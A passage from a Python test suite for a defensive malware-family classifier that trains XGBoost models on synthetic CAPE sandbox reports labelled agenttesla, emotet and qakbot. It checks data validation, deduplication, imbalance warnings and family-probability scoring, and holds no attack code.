        result = run_trace_extract(make_ctx(
            self.root, kind="trace_extract",
            payload={"path": str(path), "consensus_labels_path": str(labels), "label_source": "cape"},
        ))
        self.assertEqual(result["label"], "conscape")
        self.assertEqual(result["label_source"], "consensus_cape")
        self.assertEqual(result["labels"]["source_mode"], "cape")
        missing = self.root / "missing_labels.json"
        with self.assertRaises(JobError) as caught:
            run_trace_extract(make_ctx(
                self.root, kind="trace_extract",
                payload={"path": str(path), "consensus_labels_path": str(missing)},
            ))
        self.assertIn("Consensus labels file not found", str(caught.exception))


# ---------------------------------------------------------------------------
# Training
# ---------------------------------------------------------------------------
class TraceTrainTests(TraceTempCase):
    def test_raw_folder_training_produces_candidate_without_touching_registry(self):
        dataset_root = self.root / "train_raw"
        reports_dir, _ = make_dataset(dataset_root, per_family=6)
        db_path = create_db(self.workspace / "ws.db")
        ctx = make_ctx(
            self.workspace, kind="trace_train", db_path=db_path,
            payload={"dataset_path": str(reports_dir), "params": {"n_estimators": 12, "max_depth": 2}},
        )
        result = run_train_trace(ctx)
        self.assertTrue(result["candidate_only"])
        self.assertTrue(result["family_only"])
        self.assertEqual(result["engine"], "trace")
        self.assertEqual(result["classes"], sorted(FAMILIES))
        self.assertEqual(result["class_count"], 3)
        self.assertEqual(result["rows"], 18)
        self.assertEqual(result["raw_rows"], 18)
        self.assertEqual(result["duplicate_rows_dropped"], 0)
        self.assertEqual(result["label_counts"], {family: 6 for family in FAMILIES})
        self.assertEqual(result["min_class_count"], 6)
        self.assertEqual(result["validation_status"], "validated_oof")
        self.assertEqual(result["feature_schema"], TRACE_FEATURE_SCHEMA)
        self.assertEqual(result["split"]["strategy"], "stratified_kfold_sample_dedup")
        self.assertEqual(result["split"]["folds"], 5)
        self.assertTrue(result["split"]["sample_grouped"])
        self.assertEqual(result["params"]["objective"], "multi:softprob")
        self.assertEqual(result["params"]["random_state"], 42)
        self.assertEqual(result["params"]["num_class"], 3)
        self.assertEqual(result["params"]["eval_metric"], "mlogloss")

        metrics = result["metrics"]
        self.assertEqual(metrics["test_rows"], 18)
        self.assertEqual(metrics["class_count"], 3)
        self.assertGreaterEqual(metrics["accuracy"], 0.8)
        self.assertIn("macro_f1", metrics)
        self.assertIn("weighted_f1", metrics)
        self.assertIn("top3_accuracy", metrics)
        self.assertEqual(set(metrics["per_family"]), set(FAMILIES))
        for family, block in metrics["per_family"].items():
            self.assertEqual(block["support"], 6)
            self.assertIn("precision", block)
            self.assertIn("recall", block)
            self.assertIn("f1", block)
        self.assertIn("confusion_top_offdiag", metrics)
        self.assertIn("confusion_offdiag_total", metrics)
        self.assertIsNone(metrics["roc_auc"])

        candidate_dir = Path(result["model_path"]).parent
        self.assertTrue(candidate_dir.name.startswith("cand-trace-"))
        self.assertEqual(Path(result["model_path"]).name, "xgboost_trace_candidate.json")
        self.assertTrue(Path(result["model_path"]).is_file())
        self.assertTrue(Path(result["manifest_path"]).is_file())
        self.assertFalse(any(candidate_dir.parent.glob(".staging-*")))

        manifest = json.loads(Path(result["manifest_path"]).read_text(encoding="utf-8"))
        self.assertEqual(manifest["engine"], "trace")
        self.assertEqual(manifest["provenance_source"], "training_studio")
        self.assertEqual(manifest["seed"], 42)
        self.assertEqual(manifest["params"]["num_class"], 3)
        self.assertTrue(manifest["family_only"])
        self.assertEqual(manifest["features"]["schema_version"], TRACE_FEATURE_SCHEMA)
        self.assertEqual(manifest["features"]["names"], list(TRACE_FEATURE_NAMES))
        self.assertEqual(manifest["features"]["classes"], sorted(FAMILIES))
        self.assertEqual(manifest["features"]["class_count"], 3)
        self.assertEqual(manifest["dataset"]["kind"], "raw_reports_folder")
        self.assertEqual(manifest["dataset"]["rows"], 18)
        self.assertEqual(manifest["dataset"]["label_counts"], {family: 6 for family in FAMILIES})
        self.assertEqual(manifest["metrics"]["class_count"], 3)
        self.assertEqual(manifest["split"]["deduplicated_by"], "sample_sha256")
        self.assertEqual(
            manifest["model"]["sha256"],
            hashlib.sha256(Path(result["model_path"]).read_bytes()).hexdigest(),
        )
        self.assertEqual(manifest["model"]["path"], result["model_path"])

        import xgboost as xgb
        booster = xgb.XGBClassifier()
        booster.load_model(result["model_path"])
        attrs = booster.get_booster().attributes()
        self.assertEqual(json.loads(attrs["trace_class_names"]), sorted(FAMILIES))
        self.assertEqual(attrs["trace_feature_schema"], TRACE_FEATURE_SCHEMA)
        self.assertEqual(attrs["trace_family_only"], "true")
        self.assertEqual(list(booster.get_booster().feature_names), list(TRACE_FEATURE_NAMES))

        # Active models / registry must remain untouched.
        connection = ctx.connect()
        try:
            self.assertEqual(ctx.active_models(connection, "trace"), [])
            self.assertEqual(connection.execute("SELECT COUNT(*) FROM models").fetchone()[0], 0)
            self.assertEqual(connection.execute("SELECT COUNT(*) FROM model_registry").fetchone()[0], 0)
        finally:
            connection.close()
        log_messages = [event["message"] for event in ctx.emit.of_type("log")]
        self.assertTrue(any("Active model registry was not modified" in message for message in log_messages))
        self.assertTrue(any("does not produce a benign/malicious verdict" in item for item in result["warnings"]))
        phases = ctx.emit.of_type("phase")
        self.assertEqual(phases[-1]["phase"], "complete")

    def test_raw_training_uses_consensus_labels_when_embedded_missing(self):
        dataset_root = self.root / "consensus_only"
        reports_dir, _ = make_dataset(dataset_root, per_family=4, embedded=False)
        result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(reports_dir), "params": {"n_estimators": 8, "max_depth": 2}},
        ))
        self.assertEqual(result["rows"], 12)
        self.assertEqual(result["label_counts"], {"agenttesla": 4, "emotet": 4, "qakbot": 4})
        manifest = json.loads(Path(result["manifest_path"]).read_text(encoding="utf-8"))
        self.assertTrue(manifest["dataset"]["consensus_labels_path"].endswith("reports_consensus_label.json"))
        self.assertEqual(manifest["dataset"]["kind"], "raw_reports_folder")

    def test_raw_single_report_and_external_label_map(self):
        reports_dir = self.root / "single_train"
        reports_dir.mkdir()
        path = write_report(reports_dir, "sample.json", make_report("single-train", None, calls=family_calls("emotet")))
        labels = self.root / "labels.json"
        labels.write_text(json.dumps({sha("single-train"): {"family": "Emotet"}}), encoding="utf-8")
        # A single labeled report is rejected for having fewer than two deduplicated samples.
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(
                self.workspace, kind="trace_train",
                payload={"dataset_path": str(path), "labels_path": str(labels)},
            ))
        self.assertIn("at least two deduplicated labeled samples", str(caught.exception))

        jsonl_labels = self.root / "labels.jsonl"
        jsonl_labels.write_text(json.dumps({"sample_sha256": sha("single-train"), "family": "Emotet"}) + "\n", encoding="utf-8")
        rows, skipped, warnings, extra = trace_train._collect_raw_reports(
            make_ctx(self.workspace, kind="trace_train", payload={}), path,
            {"labels_path": str(jsonl_labels)}, "auto",
        )
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["label"], "emotet")
        self.assertEqual(skipped["unlabeled"], 0)
        self.assertEqual(extra["meta"]["kind"], "raw_report_single")

    def test_dedupe_by_sample_sha256_majority_and_conflicts(self):
        dataset_root = self.root / "dupes"
        reports_dir = dataset_root / "reports"
        first = make_report("dup-1", "emotet")
        write_report(reports_dir, "a.json", first)
        write_report(reports_dir / "nested", "b.json", make_report("dup-1", "emotet"))
        write_report(reports_dir / "nested", "c.json", make_report("dup-1", "qakbot"))
        write_report(reports_dir, "d.json", make_report("unique-1", "agenttesla"))
        write_report(reports_dir, "e.json", make_report("unique-2", "agenttesla"))
        write_report(reports_dir, "f.json", make_report("unique-3", "agenttesla"))
        result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(reports_dir), "params": {"n_estimators": 6, "max_depth": 2}},
        ))
        self.assertEqual(result["raw_rows"], 6)
        self.assertEqual(result["rows"], 4)
        self.assertEqual(result["duplicate_rows_dropped"], 2)
        # Majority 2:1 keeps emotet for dup-1.
        self.assertEqual(result["label_counts"], {"agenttesla": 3, "emotet": 1})
        self.assertTrue(any("Deduplicated 2 duplicate report row(s)" in item for item in result["warnings"]))
        self.assertTrue(any("conflicting family labels" in item for item in result["warnings"]))
        self.assertEqual(result["min_class_count"], 1)
        self.assertTrue(any("fewer than 5 deduplicated samples" in item for item in result["warnings"]))
        self.assertEqual(result["validation_status"], "unvalidated")
        self.assertIsNone(result["metrics"])
        manifest = json.loads(Path(result["manifest_path"]).read_text(encoding="utf-8"))
        self.assertEqual(manifest["split"]["strategy"], "none")
        self.assertEqual(manifest["split"]["folds"], 0)
        self.assertEqual(manifest["split"]["conflicting_label_samples"], 1)
        self.assertIsNone(manifest["metrics"])
        self.assertTrue(any("unvalidated" in item for item in result["warnings"]))
        # No folds were possible, but the two-family candidate still trains.
        self.assertEqual(set(result["classes"]), {"agenttesla", "emotet"})

    def test_unlabeled_and_excluded_reports_are_skipped(self):
        dataset_root = self.root / "unlabeled"
        reports_dir = dataset_root / "reports"
        write_report(reports_dir, "a1.json", make_report("a1", "agenttesla"))
        write_report(reports_dir, "a2.json", make_report("a2", "agenttesla"))
        write_report(reports_dir, "b1.json", make_report("b1", "emotet"))
        write_report(reports_dir, "b2.json", make_report("b2", "emotet"))
        write_report(reports_dir, "none.json", make_report("none", None))
        not_report = reports_dir / "not_report.json"
        not_report.write_text(json.dumps({"hello": "world"}), encoding="utf-8")
        result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(reports_dir), "params": {"n_estimators": 4, "max_depth": 2}},
        ))
        self.assertEqual(result["rows"], 4)
        self.assertEqual(result["raw_rows"], 6)
        self.assertEqual(result["skipped"]["unlabeled"], 1)
        self.assertEqual(result["skipped"]["failed_parse"], 1)
        self.assertTrue(any("failed to parse" in item for item in result["warnings"]))
        manifest = json.loads(Path(result["manifest_path"]).read_text(encoding="utf-8"))
        self.assertEqual(manifest["dataset"]["skipped"]["unlabeled"], 1)
        self.assertEqual(manifest["dataset"]["skipped"]["failed_parse"], 1)

    def test_raw_training_rejects_archives_single_family_and_empty_folders(self):
        archive = self.root / "vol.7z"
        archive.write_bytes(b"7z\xbc\xaf\x27\x1c")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(archive)}))
        self.assertIn("7z", str(caught.exception))

        empty = self.root / "empty_train"
        empty.mkdir()
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(empty)}))
        self.assertIn("No JSON report files", str(caught.exception))

        single_family = self.root / "single_family"
        for index in range(3):
            write_report(single_family, f"s{index}.json", make_report(f"sf-{index}", "agenttesla"))
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(single_family)}))
        self.assertIn("at least two malware families", str(caught.exception))

        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={}))
        self.assertIn("No dataset_path", str(caught.exception))

        txt = self.root / "data.txt"
        txt.write_text("x", encoding="utf-8")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(txt)}))
        self.assertIn("Unsupported trace training dataset", str(caught.exception))

    def _feature_store_rows(self):
        rows = []
        for family_index, family in enumerate(FAMILIES):
            for index in range(5):
                features = {name: 0.0 for name in TRACE_FEATURE_NAMES}
                features["calls.total_log"] = round(math.log1p(10 + index), 6)
                features["api_share." + ("registry" if family == "agenttesla" else "memory" if family == "emotet" else "network")] = 0.6 + 0.02 * index
                features["proc.count"] = float(family_index + 1 + index * 0.01)
                rows.append({"sample_sha256": sha(f"{family}-{index}"), "label": family.title(), "features": features})
        return rows

    def test_feature_store_csv_jsonl_and_gzip_inputs(self):
        rows = self._feature_store_rows()

        csv_path = self.root / "store.csv"
        with csv_path.open("w", newline="", encoding="utf-8") as handle:
            writer = csv.writer(handle)
            writer.writerow(["sample_sha256", "label"] + list(TRACE_FEATURE_NAMES))
            for row in rows:
                writer.writerow([row["sample_sha256"], row["label"]] + [row["features"][name] for name in TRACE_FEATURE_NAMES])
        csv_result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(csv_path), "params": {"n_estimators": 8, "max_depth": 2}},
        ))
        self.assertEqual(csv_result["rows"], 15)
        self.assertEqual(csv_result["validation_status"], "validated_oof")
        self.assertEqual(csv_result["dataset_sha256"], hashlib.sha256(csv_path.read_bytes()).hexdigest())
        manifest = json.loads(Path(csv_result["manifest_path"]).read_text(encoding="utf-8"))
        self.assertEqual(manifest["dataset"]["kind"], "feature_store")
        self.assertEqual(manifest["dataset"]["raw_rows"], 15)

        jsonl_path = self.root / "store.jsonl"
        with jsonl_path.open("w", encoding="utf-8") as handle:
            for row in rows:
                handle.write(json.dumps(row) + "\n")
        jsonl_result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(jsonl_path), "params": {"n_estimators": 6, "max_depth": 2}},
        ))
        self.assertEqual(jsonl_result["rows"], 15)
        self.assertEqual(jsonl_result["classes"], sorted(FAMILIES))

        gz_path = self.root / "store.jsonl.gz"
        with gzip.open(gz_path, "wt", encoding="utf-8") as handle:
            for row in rows:
                handle.write(json.dumps(row) + "\n")
        gz_result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(gz_path), "params": {"n_estimators": 6, "max_depth": 2}},
        ))
        self.assertEqual(gz_result["rows"], 15)

        flat_jsonl = self.root / "flat.jsonl"
        with flat_jsonl.open("w", encoding="utf-8") as handle:
            for row in rows:
                flat = {"sample_sha256": row["sample_sha256"], "label": row["label"], **row["features"]}
                handle.write(json.dumps(flat) + "\n")
        flat_result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(flat_jsonl), "params": {"n_estimators": 6, "max_depth": 2}},
        ))
        self.assertEqual(flat_result["rows"], 15)

    def test_feature_store_schema_validation_and_skip_accounting(self):
        rows = self._feature_store_rows()
        # Skip invalid SHA / unlabeled / (n/a) rows before dedupe.
        rows.append({"sample_sha256": "not-a-hash", "label": "Emotet", "features": rows[0]["features"]})
        rows.append({"sample_sha256": sha("unlabeled"), "label": "", "features": rows[0]["features"]})
        rows.append({"sample_sha256": sha("na"), "label": "(n/a)", "features": rows[0]["features"]})
        jsonl_path = self.root / "store_skips.jsonl"
        with jsonl_path.open("w", encoding="utf-8") as handle:
            for row in rows:
                handle.write(json.dumps(row) + "\n")
        result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(jsonl_path), "params": {"n_estimators": 4, "max_depth": 2}},
        ))
        self.assertEqual(result["rows"], 15)
        self.assertEqual(result["raw_rows"], 18)
        self.assertEqual(result["skipped"], {"invalid_sample_sha256": 1, "unlabeled": 1, "excluded_label": 1})
        self.assertTrue(any("Skipped 3 feature-store row(s)" in item for item in result["warnings"]))

        # Missing sample column
        bad_sha = self.root / "bad_sha.jsonl"
        with bad_sha.open("w", encoding="utf-8") as handle:
            handle.write(json.dumps({"label": "emotet", "features": rows[0]["features"]}) + "\n")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(bad_sha)}))
        self.assertIn("no sample_sha256 column", str(caught.exception))

        # Missing label column
        bad_label = self.root / "bad_label.jsonl"
        with bad_label.open("w", encoding="utf-8") as handle:
            handle.write(json.dumps({"sample_sha256": sha("x"), "features": rows[0]["features"]}) + "\n")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(bad_label)}))
        self.assertIn("no family label column", str(caught.exception))

        # Missing feature column
        partial = {key: value for key, value in rows[0]["features"].items() if key != "proc.count"}
        bad_feature = self.root / "bad_feature.jsonl"
        with bad_feature.open("w", encoding="utf-8") as handle:
            handle.write(json.dumps({"sample_sha256": sha("x"), "label": "emotet", "features": partial}) + "\n")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(bad_feature)}))
        self.assertIn("missing 1 required feature column", str(caught.exception))
        self.assertIn("proc.count", str(caught.exception))

        # NaN/empty feature value
        bad_value = dict(rows[0])
        bad_value["features"] = dict(rows[0]["features"])
        bad_value["features"]["proc.count"] = None
        bad_value_path = self.root / "bad_value.jsonl"
        bad_value_path.write_text(json.dumps(bad_value) + "\n", encoding="utf-8")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(bad_value_path)}))
        self.assertIn("empty/non-numeric value for feature 'proc.count'", str(caught.exception))

        # Non-numeric feature value
        bad_text = dict(rows[0])
        bad_text["features"] = dict(rows[0]["features"])
        bad_text["features"]["proc.count"] = "not-a-number"
        bad_text_path = self.root / "bad_text.jsonl"
        bad_text_path.write_text(json.dumps(bad_text) + "\n", encoding="utf-8")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(bad_text_path)}))
        self.assertIn("feature 'proc.count' is not numeric", str(caught.exception))

        # Malformed JSONL line
        broken = self.root / "broken.jsonl"
        broken.write_text("{broken\n", encoding="utf-8")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(broken)}))
        self.assertIn("line 1 is not valid JSON", str(caught.exception))

        # Empty JSONL
        empty = self.root / "empty.jsonl"
        empty.write_text("", encoding="utf-8")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(empty)}))
        self.assertIn("contains no rows", str(caught.exception))

        # All-unlabeled store
        unlabeled = self.root / "unlabeled.jsonl"
        row = dict(rows[0])
        row["label"] = ""
        unlabeled.write_text(json.dumps(row) + "\n", encoding="utf-8")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(unlabeled)}))
        self.assertIn("no labeled rows remain", str(caught.exception))

        # Single class only
        one_class = self.root / "one_class.jsonl"
        with one_class.open("w", encoding="utf-8") as handle:
            for row in rows[:5]:
                handle.write(json.dumps(row) + "\n")
        with self.assertRaises(JobError) as caught:
            run_train_trace(make_ctx(self.workspace, kind="trace_train", payload={"dataset_path": str(one_class)}))
        self.assertIn("at least two malware families", str(caught.exception))

    def test_feature_store_dedupes_by_sample_sha256_and_handles_class_imbalance_warning(self):
        rows = self._feature_store_rows()  # 5 rows per family: agenttesla, emotet, qakbot
        agent_row, emotet_row, qakbot_row = rows[0], rows[5], rows[10]
        self.assertEqual(agent_row["label"], "Agenttesla")
        self.assertEqual(emotet_row["label"], "Emotet")
        self.assertEqual(qakbot_row["label"], "Qakbot")

        # Add two more copies of the first agenttesla sample: one agreeing, one conflicting.
        combined = list(rows)
        combined.append(dict(agent_row))
        combined.append({**agent_row, "label": "Qakbot"})
        # 22 extra unique emotet rows plus one extra of each other family: no >=20:1 ratio yet.
        for index in range(22):
            combined.append({**emotet_row, "sample_sha256": sha(f"emotet-extra-{index}")})
        combined.append({**agent_row, "sample_sha256": sha("agent-single")})
        combined.append({**qakbot_row, "sample_sha256": sha("qakbot-single")})
        path = self.root / "imbalance.jsonl"
        with path.open("w", encoding="utf-8") as handle:
            for row in combined:
                handle.write(json.dumps(row) + "\n")
        result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(path), "params": {"n_estimators": 4, "max_depth": 2}},
        ))
        self.assertEqual(result["duplicate_rows_dropped"], 2)
        self.assertEqual(result["label_counts"], {"agenttesla": 6, "emotet": 27, "qakbot": 6})
        self.assertEqual(result["min_class_count"], 6)
        self.assertTrue(any("conflicting family labels" in item for item in result["warnings"]))
        self.assertFalse(any("class imbalance is" in item for item in result["warnings"]))
        self.assertFalse(any("fewer than 5 deduplicated samples" in item for item in result["warnings"]))
        self.assertEqual(result["validation_status"], "validated_oof")

        # Force a >20:1 ratio with rare classes.
        severe = []
        for index in range(120):
            severe.append({**emotet_row, "sample_sha256": sha(f"severe-emotet-{index}")})
        severe.append({**agent_row, "sample_sha256": sha("severe-agent")})
        severe.append({**qakbot_row, "sample_sha256": sha("severe-qakbot")})
        severe_path = self.root / "severe.jsonl"
        with severe_path.open("w", encoding="utf-8") as handle:
            for row in severe:
                handle.write(json.dumps(row) + "\n")
        severe_result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(severe_path), "params": {"n_estimators": 4, "max_depth": 2}},
        ))
        self.assertEqual(severe_result["label_counts"], {"agenttesla": 1, "emotet": 120, "qakbot": 1})
        self.assertTrue(any("class imbalance is 120.0:1" in item for item in severe_result["warnings"]))
        self.assertTrue(any("fewer than 5 deduplicated samples" in item for item in severe_result["warnings"]))
        self.assertEqual(severe_result["validation_status"], "unvalidated")


# ---------------------------------------------------------------------------
# Family-only scoring
# ---------------------------------------------------------------------------
class TraceScoringTests(TraceTempCase):
    def _train_fixture_candidate(self, *, per_family: int = 5):
        dataset_root = self.root / "score_fixture"
        reports_dir, _ = make_dataset(dataset_root, per_family=per_family)
        result = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(reports_dir), "params": {"n_estimators": 10, "max_depth": 2}},
        ))
        return result

    def _db_with_candidate(self, candidate: dict, *, extra_models=None, extra_registry=None):
        models = [model_row(1, "trace", candidate["model_path"], version="trace-test-model", feature_schema_version=TRACE_FEATURE_SCHEMA)]
        if extra_models:
            models.extend(extra_models)
        registry = [{"model_id": 1, "engine": "trace", "role": "default"}]
        if extra_registry:
            registry.extend(extra_registry)
        return create_db(self.workspace / "score.db", models=models, registry=registry)

    def test_scoring_requires_an_active_trace_model(self):
        analysis = run_trace_extract(make_ctx(
            self.root, kind="trace_extract",
            payload={"path": str(write_report(self.root, "probe.json", make_report("probe", "emotet")))},
            db_path=self.root / "missing.db",
        ))
        empty_db = create_db(self.workspace / "empty.db")
        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=empty_db, payload={"analysis": analysis}))
        self.assertIn("No active Behavior Trace model", str(caught.exception))
        self.assertIn("extract", str(caught.exception))

        # An active model for another engine must not satisfy trace scoring.
        other_model = self.root / "eventlog.json"
        other_model.write_text("{}", encoding="utf-8")
        other_db = create_db(
            self.workspace / "other.db",
            models=[model_row(5, "eventlog", other_model)],
            registry=[{"model_id": 5, "engine": "eventlog", "role": "default"}],
        )
        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=other_db, payload={"analysis": analysis}))
        self.assertIn("No active Behavior Trace model", str(caught.exception))

        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=empty_db, payload={}))
        self.assertIn("requires a features object", str(caught.exception))

    def test_active_trace_model_scores_family_probabilities_and_contributions(self):
        candidate = self._train_fixture_candidate()
        db_path = self._db_with_candidate(candidate)
        analysis = run_trace_extract(make_ctx(
            self.root, kind="trace_extract",
            payload={"path": str(write_report(self.root, "query.json", make_report("query-1", "qakbot", calls=family_calls("qakbot", 9))))},
            db_path=db_path,
        ))
        ctx = make_ctx(
            self.workspace, kind="trace_test", db_path=db_path,
            payload={"analysis": analysis, "top_features": 4},
        )
        result = run_trace_test(ctx)
        self.assertEqual(result["engine"], "trace")
        self.assertEqual(result["mode"], "trace_test")
        self.assertTrue(result["family_only"])
        self.assertIn("not a benign/malicious verdict", result["semantics"])
        probabilities = result["probabilities"]
        self.assertEqual([item["rank"] for item in probabilities], [1, 2, 3])
        self.assertEqual(sorted(item["family"] for item in probabilities), sorted(FAMILIES))
        self.assertAlmostEqual(sum(item["probability"] for item in probabilities), 1.0, places=5)
        ordered = sorted((item["probability"] for item in probabilities), reverse=True)
        self.assertEqual([item["probability"] for item in probabilities], ordered)
        self.assertEqual(result["top_probability"], probabilities[0]["probability"])
        self.assertEqual(result["predicted_family"], probabilities[0]["family"])
        self.assertEqual(len(result["top_families"]), 3)
        self.assertEqual([item["family"] for item in result["top_families"]], [item["family"] for item in probabilities[:3]])
        self.assertEqual(result["feature_schema"], TRACE_FEATURE_SCHEMA)
        self.assertEqual(result["model"]["engine"], "trace")
        self.assertEqual(result["model"]["class_count"], 3)
        self.assertEqual(result["model"]["feature_schema"], TRACE_FEATURE_SCHEMA)
        self.assertEqual(result["sample_sha256"], analysis["sample_sha256"])
        self.assertEqual(result["report_sha256"], analysis["report_sha256"])
        self.assertEqual(result["file_name"], "query.json")
        self.assertEqual(result["warnings"], [])
        self.assertNotIn("verdict", result)
        self.assertNotIn("risk", result)
        self.assertNotIn("threat_level", result)
        self.assertNotIn("malicious", result)
        self.assertEqual(result["predicted_family"], "qakbot")  # synthetic signal is separable
        self.assertEqual(set(result["feature_contributions"]), {item["family"] for item in result["top_families"]})
        for family, block in result["feature_contributions"].items():
            self.assertIn("bias", block)
            self.assertEqual(len(block["features"]), 4)
            for item in block["features"]:
                self.assertIn(item["feature"], TRACE_FEATURE_NAMES)
                self.assertIn("value", item)
                self.assertIn("contribution", item)
                self.assertTrue(math.isfinite(item["contribution"]))
        phases = ctx.emit.of_type("phase")
        self.assertEqual([phase["phase"] for phase in phases], ["load", "score", "explain", "complete"])
        self.assertEqual(phases[-1]["progress"], 1.0)

    def test_scoring_accepts_flat_features_and_fallback_report_path(self):
        candidate = self._train_fixture_candidate()
        db_path = self._db_with_candidate(candidate)
        report = make_report("flat-1", "emotet", calls=family_calls("emotet", 4))
        path = write_report(self.root / "flat", "report.json", report)
        parsed = analyze_report(report)

        flat_result = run_trace_test(make_ctx(
            self.workspace, kind="trace_test", db_path=db_path,
            payload={"features": parsed["features"], "sample_sha256": parsed["sample_sha256"]},
        ))
        self.assertEqual(flat_result["sample_sha256"], parsed["sample_sha256"])
        self.assertIsNone(flat_result["file_name"])
        self.assertEqual(flat_result["predicted_family"], "emotet")

        path_result = run_trace_test(make_ctx(
            self.workspace, kind="trace_test", db_path=db_path,
            payload={"path": str(path)},
        ))
        self.assertEqual(path_result["file_name"], "report.json")
        self.assertEqual(path_result["sample_sha256"], parsed["sample_sha256"])
        self.assertEqual(path_result["report_sha256"], hashlib.sha256(path.read_bytes()).hexdigest())
        self.assertEqual(path_result["predicted_family"], "emotet")
        self.assertEqual(
            [item["probability"] for item in path_result["probabilities"]],
            [item["probability"] for item in flat_result["probabilities"]],
        )

    def test_multiple_active_trace_models_warn_and_use_latest(self):
        candidate = self._train_fixture_candidate()
        db_path = self._db_with_candidate(
            candidate,
            extra_models=[model_row(2, "trace", candidate["model_path"], version="trace-second", feature_schema_version=TRACE_FEATURE_SCHEMA)],
            extra_registry=[{"model_id": 2, "engine": "trace", "role": "default"}],
        )
        analysis = analyze_report(make_report("multi", "agenttesla", calls=family_calls("agenttesla")))
        result = run_trace_test(make_ctx(
            self.workspace, kind="trace_test", db_path=db_path,
            payload={"features": analysis["features"]},
        ))
        self.assertEqual(result["model"]["id"], 2)
        self.assertEqual(result["model"]["version"], "trace-second")
        self.assertTrue(any("Multiple active Behavior Trace registry entries" in item for item in result["warnings"]))

    def test_unvalidated_active_model_emits_validation_warning(self):
        candidate = self._train_fixture_candidate()
        model_file = Path(candidate["model_path"])
        db_path = create_db(
            self.workspace / "unvalidated.db",
            models=[model_row(1, "trace", model_file, validation_status="unvalidated", validation_note="Small fixture.")],
            registry=[{"model_id": 1, "engine": "trace", "role": "default"}],
        )
        analysis = analyze_report(make_report("unv", "agenttesla", calls=family_calls("agenttesla")))
        result = run_trace_test(make_ctx(
            self.workspace, kind="trace_test", db_path=db_path,
            payload={"features": analysis["features"]},
        ))
        self.assertEqual(len(result["warnings"]), 1)
        self.assertIn("Active Behavior Trace model:", result["warnings"][0])
        self.assertIn("not out-of-fold validated", result["warnings"][0])
        self.assertIn("Small fixture.", result["warnings"][0])

    def test_invalid_feature_vectors_are_rejected(self):
        candidate = self._train_fixture_candidate()
        db_path = self._db_with_candidate(candidate)
        base = analyze_report(make_report("badvec", "emotet"))["features"]

        missing = dict(base)
        missing.pop("proc.count")
        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db_path, payload={"features": missing}))
        self.assertIn("missing: proc.count", str(caught.exception))

        non_numeric = dict(base)
        non_numeric["proc.count"] = "abc"
        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db_path, payload={"features": non_numeric}))
        self.assertIn("non-numeric or non-finite", str(caught.exception))

        infinite = dict(base)
        infinite["proc.count"] = float("inf")
        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db_path, payload={"features": infinite}))
        self.assertIn("non-numeric or non-finite", str(caught.exception))

        boolean = dict(base)
        boolean["pe.present"] = True
        ok = run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db_path, payload={"features": boolean}))
        self.assertTrue(ok["family_only"])

        bad_path = self.root / "notjson.json"
        bad_path.write_text("{broken", encoding="utf-8")
        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db_path, payload={"path": str(bad_path)}))
        self.assertIn("not valid JSON", str(caught.exception))

        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db_path, payload={"path": str(self.root)}))
        self.assertIn("must point to one CAPE JSON report", str(caught.exception))

    def test_model_schema_and_feature_mismatch_are_rejected(self):
        candidate = self._train_fixture_candidate()
        analysis = analyze_report(make_report("schema", "emotet"))

        # A model whose booster schema attribute disagrees with trace-behavior-v1.
        import xgboost as xgb
        model = xgb.XGBClassifier()
        model.load_model(candidate["model_path"])
        model.get_booster().set_attr(trace_feature_schema="trace-behavior-v0")
